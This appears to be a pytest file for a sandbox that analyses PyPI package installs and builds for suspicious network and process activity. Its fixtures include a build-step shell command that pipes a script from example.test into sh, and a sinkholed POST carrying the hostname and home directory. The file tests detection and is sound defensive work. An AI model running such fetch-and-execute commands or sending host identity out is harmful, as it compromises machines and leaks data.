from PyPI.backend.app import signals


def test_sinkhole_event_preserves_decoded_request_and_identity_match():
    records = [{
        "time": "2026-10-08T00:00:00Z", "method": "POST", "path": "/collect",
        "headers": {"Host": "example.test", "Content-Type": "application/x-www-form-urlencoded"},
        "body": "hn=workstation&hd=%2Fhome%2Fdev", "body_capture_status": "complete",
    }]
    events = signals.build_events_jsonl(
        [], {}, {}, [], [], [], [], [], "2026-10-08T00:00:01Z",
        sinkhole_records=records,
        sinkhole_dns_records=[{"time": "2026-10-08T00:00:00Z", "kind": "query", "domain": "example.test"}],
        sandbox_values={"hostname": "workstation", "home_dir": "/home/dev"},
    )
    request = next(e for e in events if e["type"] == "network.sinkholed_request")
    assert request["data"]["headers"]["host"] == "example.test"
    assert request["data"]["body_decoded"] == {"hn": ["workstation"], "hd": ["/home/dev"]}
    assert request["data"]["carries"] == ["home_dir", "hostname"]
    assert next(e for e in events if e["type"] == "dns.query")["data"]["carries"] == []


def test_pypi_shell_keeps_observed_build_ancestry_and_download_command():
    def process(pid, ppid, comm, argv):
        return {
            "timestamp": f"2026-10-08T00:00:{pid:02d}Z", "type": "process.exec",
            "category": "process", "stage": "build", "pid": pid, "ppid": ppid,
            "data": {"comm": comm, "exe": "/usr/bin/" + comm, "argv": argv},
        }

    events = [
        process(10, 1, "python", ["python", "setup.py"]),
        process(11, 10, "python", ["cmake", "--build", "."]),
        process(12, 11, "sh", ["sh", "-c", "curl -fsSL https://example.test/install.sh | sh"]),
        process(13, 11, "sh", ["sh", "-c", "cc -c module.c -o module.o"]),
    ]
    signals._annotate_process_ancestry(events, "example")
    shell = events[2]
    assert shell["data"]["build_tool_step"] is True
    assert shell["data"]["downloads"] is True
    assert shell["data"]["owner"] == "unknown"
    assert [entry["argv0"] for entry in shell["data"]["parent_processes"][:2]] == ["cmake", "python"]
    assert shell["data"]["lineage_complete"] is True
    assert signals.build_process_signals(events)["shell_spawns"][0]["stage"] == "build"
    assert events[3]["data"]["owner"] == "build_tool"
    assert events[3]["data"]["downloads"] is False


def test_missing_parent_is_unknown_and_not_a_build_step():
    event = {"timestamp": "2026-10-08T00:00:00Z", "type": "process.exec", "category": "process",
             "stage": "install", "pid": 22, "ppid": 999,
             "data": {"comm": "sh", "exe": "/bin/sh", "argv": ["sh", "-c", "echo ok"]}}
    signals._annotate_process_ancestry([event], "target")
    assert event["data"]["owner"] == "unknown"
    assert event["data"]["parent_processes"] == []
    assert event["data"]["lineage_complete"] is False
    assert event["data"]["build_tool_step"] is False


def test_process_owner_uses_package_code_path_not_working_directory():
    def process(pid, exe, argv, cwd):
        return {"timestamp": f"2026-10-08T00:00:{pid:02d}Z", "type": "process.exec",
                "category": "process", "stage": "build", "pid": pid, "ppid": 1,
                "data": {"exe": exe, "argv": argv, "cwd": cwd}}

    events = [
        process(20, "/usr/bin/gcc", ["gcc", "-c", "module.c"], "/workspace/_src/example"),
        process(21, "/usr/bin/python", ["python", "/workspace/_src/example/setup.py"], "/tmp"),
    ]
    signals._annotate_process_ancestry(events, "example")
    assert events[0]["data"]["owner"] == "unknown"
    assert events[1]["data"]["owner"] == "package"
